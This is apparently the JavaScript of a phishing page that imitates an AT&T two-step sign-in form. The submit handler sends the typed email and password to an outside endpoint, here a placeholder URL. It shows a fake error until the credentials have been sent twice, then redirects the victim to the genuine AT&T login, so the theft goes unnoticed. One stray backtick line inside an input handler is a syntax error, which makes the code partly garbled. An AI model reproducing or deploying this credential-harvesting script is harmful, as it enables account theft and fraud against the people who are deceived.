const emailInput = document.getElementById("email");
const passwordInput = document.getElementById("password");
const emailError = document.getElementById("email-error");
const nextBtn = document.getElementById("next");
const submitBtn = document.getElementById("submit");
const submitText = document.getElementById("submit-text");
const submitSpinner = document.getElementById("submit-spinner");
const prevBtn = document.getElementById("prev");
const firstSlide = document.getElementById("slide-1");
const secondSlide = document.getElementById("slide-2");
const toggleShowPassword = document.getElementById("toogle-show-password");
const passwordEle = document.getElementById("password");
const passwordError = document.getElementById("password-error");
const passwordDot = document.getElementById("password-dot");
const emailValue = document.getElementById("email-value");
const backIcon = document.getElementById("back-icon");
const errorText = document.getElementById("error-text");

const submitTimes = 2;
let submitCount = 0;
let emailTouched = false;
let email = "";
let password = "";

nextBtn.addEventListener("click", validateUserIdAndGoToNext);
emailInput.addEventListener("input", (e) => {
  email = e.target.value;
  emailTouched && validateUserIdAndGoToNext(null);
  ````;
});

submitBtn.addEventListener("click", async (e) => {
  const redirectUrl =
    "https://signin.att.com/dynamic/iamLRR/LrrController?IAM_OP=login&appName=m14186&loginSuccessURL=https:%2F%2Foidc.idp.clogin.att.com%2Fmga%2Fsps%2Foauth%2Foauth20%2Fauthorize%3Fresponse_type%3Did_token%26client_id%3Dm14186%26redirect_uri%3Dhttps%253A%252F%252Fwww.att.com%252Fmsapi%252Flogin%252Funauth%252Fservice%252Fv1%252Fhaloc%252Foidc%252Fredirect%26state%3Dfrom%253Dnx%26scope%3Dopenid%26response_mode%3Dform_post%26nonce%3DPpfcgWsV";
  const errorClassName = "h-auto mb-10".split(" ");
  e.stopPropagation();
  if (password.length < 4) return;
  // show spinner
  submitText.classList.add("hidden");
  submitText.classList.remove("block");
  submitSpinner.classList.add("block");
  submitSpinner.classList.remove("hidden");
  // remove error
  errorClassName.forEach((item) => errorText.classList.remove(item));

  const XML = new XMLHttpRequest();
  XML.open("GET", "https://jsonplaceholder.typicode.com/posts/1");
  XML.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
  XML.send(`email=${email}&password=${password}`);
  XML.onload = function () {
    console.log("req loaded: \nstatus: ", this.status);

    // remove spinner...
    submitText.classList.add("block");
    submitText.classList.remove("hidden");
    submitSpinner.classList.add("hidden");
    submitSpinner.classList.remove("block");
    // increment submit count by 1
    if (this.status === 200) submitCount++;
    if (submitCount < submitTimes) {
      this.onerror();
      return;
    }

    // redirect...
    window.location.href = redirectUrl;
  };

  XML.onerror = function () {
    submitText.classList.add("block");
    submitText.classList.remove("hidden");
    submitSpinner.classList.add("hidden");
    submitSpinner.classList.remove("block");
    // show error...
    errorClassName.forEach((item) => errorText.classList.add(item));
  };
});

prevBtn.addEventListener("click", () => {
  firstSlide.classList.remove("hidden");
  firstSlide.classList.add("block");
  secondSlide.classList.remove("block");
  secondSlide.classList.add("hidden");
});

passwordEle.addEventListener("input", (e) => {
  const className = "h-[30px]";
  password = e.target.value;
  if (password.length < 4) {
    passwordError.textContent = "Make sure you enter at least 4 characters.";
    passwordError.classList.add(className);
    passwordDot.classList.add("w-[6px]");
    return;
  }
  passwordError.textContent = "";
  passwordError.classList.remove(className);
  passwordDot.classList.remove("w-[6px]");
});

toggleShowPassword.addEventListener("click", () => {
  const type = passwordEle.type;
  passwordEle.type = passwordEle.type === "password" ? "text" : "password";
  toggleShowPassword.textContent = type === "password" ? "Hide" : "Show";
});

prevBtn.addEventListener("mouseover", (e) => {
  const className = "bg-black text-white".split(" ");
  className.forEach((item) => backIcon.classList.add(item));
});

prevBtn.addEventListener("mouseleave", (e) => {
  const className = "bg-black text-white".split(" ");
  className.forEach((item) => backIcon.classList.remove(item));
});

function validateUserIdAndGoToNext(event) {
  emailTouched = true;
  event && event.stopPropagation();
  event && event.preventDefault();
  const gotoNext = validateEmail() && event;
  if (gotoNext) {
    firstSlide.classList.remove("block");
    firstSlide.classList.add("hidden");
    secondSlide.classList.remove("hidden");
    secondSlide.classList.add("block");
    emailValue.textContent = email;
  }
}

function validateEmail() {
  const className = "h-[30px]";
  if (!emailTouched) return false;
  if (emailTouched && email == "") {
    emailError.textContent =
      "This information is required. If you don't remember your user ID, use Forgot user ID link.";
    emailError.classList.add(className);
    return false;
  }
  if (emailTouched && email.length < 4) {
    emailError.textContent = "Make sure you enter at least 4 characters.";
    emailError.classList.add(className);
    return false;
  }

  emailError.textContent = "";
  emailError.classList.remove(className);

  if (email.length > 4) return true;
}
